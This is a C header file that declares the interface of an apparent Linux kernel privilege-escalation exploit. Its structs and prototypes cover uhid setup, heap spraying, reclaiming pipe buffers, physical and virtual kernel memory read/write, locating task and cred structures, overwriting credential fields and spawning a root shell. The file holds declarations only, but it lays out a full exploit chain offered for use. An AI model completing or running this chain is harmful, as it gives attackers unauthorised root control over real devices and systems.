#ifndef PAYLOAD_H
#define PAYLOAD_H

#include <stdint.h>
#include <stddef.h>
#include <stdbool.h>
#include <sys/types.h>

enum stage_result {
    STAGE_OK = 0,
    STAGE_FAIL_ENV = 1,
    STAGE_FAIL_PROFILE = 2,
    STAGE_FAIL_CPU = 3,
    STAGE_FAIL_UHID = 4,
    STAGE_FAIL_SPRAY = 5,
    STAGE_FAIL_PIPE = 6,
    STAGE_FAIL_PHYS = 7,
    STAGE_FAIL_CRED = 8,
    STAGE_FAIL_UNKNOWN = 9,
};

struct payload_ctx {
    int uhid_fd;
    int pipe_fds[2];
    uint64_t boot_id_hash;
    uint64_t cred_addr;
    uint64_t task_addr;
    uint64_t init_task;
    unsigned long self_uid;
    unsigned long self_gid;
    char selinux_context[64];
    bool primitives_ready;
};

struct phys_layout {
    uint64_t direct_map_base;
    uint64_t phys_offset;
    uint64_t kernel_text;
    bool valid;
};

struct pipe_carrier {
    uint64_t page;
    uint64_t pipe_buffer;
    unsigned int index;
    unsigned int len;
    bool bound;
};

struct cred_snapshot {
    uint32_t uid, gid, suid, sgid, euid, egid, fsuid, fsgid;
    uint64_t cap_inheritable, cap_permitted, cap_effective, cap_bset, cap_ambient;
    uint64_t security;
    bool captured;
};

#define PAYLOAD_TRACE(fmt, ...) ((void)0)

enum stage_result exploit_attempt(struct payload_ctx *ctx);

bool read_boot_id(struct payload_ctx *ctx);
enum stage_result verify_real_uhid(struct payload_ctx *ctx);
bool pin_cpu(int cpu);

bool run_spray_phase(struct payload_ctx *ctx);
bool build_timing_collisions(struct payload_ctx *ctx);

bool prepare_pipe_reclaim(struct payload_ctx *ctx);
bool pipe_cache_gate(struct payload_ctx *ctx);
bool find_live_pipe_buffer(struct payload_ctx *ctx, struct pipe_carrier *out);
bool bind_live_pipe_buffer(struct payload_ctx *ctx, struct pipe_carrier *out);

bool scan_direct_map(struct payload_ctx *ctx, struct phys_layout *layout);
bool load_physical_layout(struct payload_ctx *ctx, struct phys_layout *layout);
int  pipe_physical_read(struct payload_ctx *ctx, uint64_t phys, void *buf, size_t len);
int  pipe_physical_write(struct payload_ctx *ctx, uint64_t phys, const void *buf, size_t len);

int  kernel_read_virtual(struct payload_ctx *ctx, uint64_t vaddr, void *buf, size_t len);
int  kernel_write_virtual(struct payload_ctx *ctx, uint64_t vaddr, const void *buf, size_t len);
bool kernel_list_pointer(struct payload_ctx *ctx, uint64_t head, uint64_t *first);

bool find_task_stable(struct payload_ctx *ctx);
bool validate_init_task_layout(struct payload_ctx *ctx);
bool validate_kernel_root_cred(struct payload_ctx *ctx);
bool capture_user_security_state(struct payload_ctx *ctx);
bool capture_credential_syscall_state(struct payload_ctx *ctx);
int  write_cred_fields(struct payload_ctx *ctx);
int  restore_cred_fields(struct payload_ctx *ctx, const struct cred_snapshot *snap);
bool verify_cred_fields(struct payload_ctx *ctx);
bool cred_fields_equal(const struct cred_snapshot *a, const struct cred_snapshot *b);
bool root_shell_security_gate(struct payload_ctx *ctx);

enum stage_result run_stage8_root_probe(struct payload_ctx *ctx);
bool validate_root_child_report(struct payload_ctx *ctx);
void fill_root_child_report(struct payload_ctx *ctx, char *out, size_t cap);

bool confirm_stage0_baseline(struct payload_ctx *ctx);
bool confirm_stage0_cycle(struct payload_ctx *ctx);

pid_t exec_child(struct payload_ctx *ctx);
bool waitpid_exact(pid_t pid, int *status);
bool terminate_and_reap(pid_t pid);

void die(const char *msg);
uint64_t monotonic_ns(void);

#endif

